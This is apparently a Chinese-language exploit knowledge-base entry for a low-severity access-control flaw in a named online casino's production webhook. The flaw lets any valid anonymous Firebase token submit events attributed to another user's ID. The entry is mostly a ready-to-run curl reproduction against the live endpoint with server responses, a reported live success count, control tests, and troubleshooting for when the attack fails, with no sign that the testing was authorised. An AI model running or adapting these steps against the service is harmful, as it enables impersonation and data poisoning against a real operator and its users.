# flow-webhook /collect：Bearer 仅校 JWT 签名，不校验 userId 与 token 主体绑定（可冒充任意 userId 注入事件）

## 原理与边界
- `POST https://flow-webhook.crowncoinscasino.com/collect` 只验证 `Authorization: Bearer <Firebase ID Token>` 的签名与有效性（RS256，篡改 payload 即拒），**不校验请求体 userId 与 token 的 sub/user_id 是否一致**；sentAt 也不校验（可回填历史时间）。
- 匿名身份可经既有匿名注册链无限铸取合法 token（见 KB 条目 firebase-anonymous-signup-appcheck-only-minting），因此任意人可向该服务写入伪造归属用户的业务事件（数据污染/冒充归属）。
- 影响边界：未发现读回接口，未证明下游资金/风控消费该事件流 → 定级 low（broken-access-control）。

## 前置条件
1. 任取 Firebase 项目 crowncoins-casino 的有效 ID Token（匿名注册链可获得即可），token 的 sub 与要冒充的目标 userId **不同**——这本身就是利用条件，不是障碍。
2. 目标经 Cloudflare 前置，curl 建议加 `--http1.1`。

## 复现
### ① 冒充他人 userId 提交事件（实测 4/4 命中）
```bash
curl --http1.1 -X POST https://flow-webhook.crowncoinscasino.com/collect \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer <REDACTED 合法 Firebase ID Token, sub=JbTWkSM19kNzYqKz0m11X0RC3Ep2>" \
  -d '{"name":"app.i3943spoof","userId":"9332859","payload":{"probe":"i3943"},"sentAt":"2026-11-04T13:00:00.000Z"}'
```
→ HTTP/1.1 201 Created（178B）
```json
{"status":"success","message":"Event collected successfully","event":{"name":"app.i3943spoof","userId":"9332859","payload":{"probe":"i3943"},"sentAt":"2026-11-04T13:00:00.000Z"}}
```
### ② 对照：签名确实被校验，缺口仅在身份绑定
同上请求，把 token 的 payload 改动后保留原 RS256 签名：
→ HTTP/1.1 403 `{"message":"Invalid token","error":"Forbidden","statusCode":403}`
### ③ 对照：鉴权层是本接口唯一门禁
- 无 Authorization 头 → 403 `{"message":"Authorization header is missing","error":"Forbidden","statusCode":403}`
- `Authorization: Bearer abc` → 403 `{"message":"Invalid token"}`
- name 非 `app` 前缀 → 403 `"Event name must start with the origin: app"`

## 判据
- 合法 token + 他人 userId → 201 且响应原样回显所提交 userId，即证明服务端接受与 token 主体不一致的归属，事件归属可伪造。
- 篡改 payload 保留签名 → 403，证明校验仅覆盖签名完整性，无主体绑定校验（auth 层强度正常，缺口在绑定逻辑）。

## 失败时的常见原因
- 403 Invalid token：Firebase ID Token 过期（约 1h 有效期）或项目不符 → 重新走匿名注册链铸新 token。
- 403 "Event name must start with the origin: app"：事件名必须以 `app.` 开头。
- 偶发连接重置：目标是 CF 前置，换 `--http1.1` / 直连重试；本接口正常业务态只有 201/403 两种。